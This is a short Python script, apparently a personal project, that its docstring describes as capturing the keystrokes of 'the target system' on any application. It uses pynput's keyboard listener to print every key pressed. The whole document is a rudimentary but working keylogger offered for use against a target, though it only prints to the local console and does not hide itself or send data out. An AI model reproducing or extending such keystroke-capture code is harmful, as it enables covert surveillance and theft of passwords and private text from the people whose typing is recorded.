"""
Author: @mydoghaslice
Date: December 2026
Description: As the name suggests this is a program that when running will capture the keystrokes of the target system on hopefully any application
"""

from pynput import keyboard

def on_press(key):
    print(f"Key pressed: {key}")

listener = keyboard.Listener(on_press=on_press)

listener.start()
listener.join()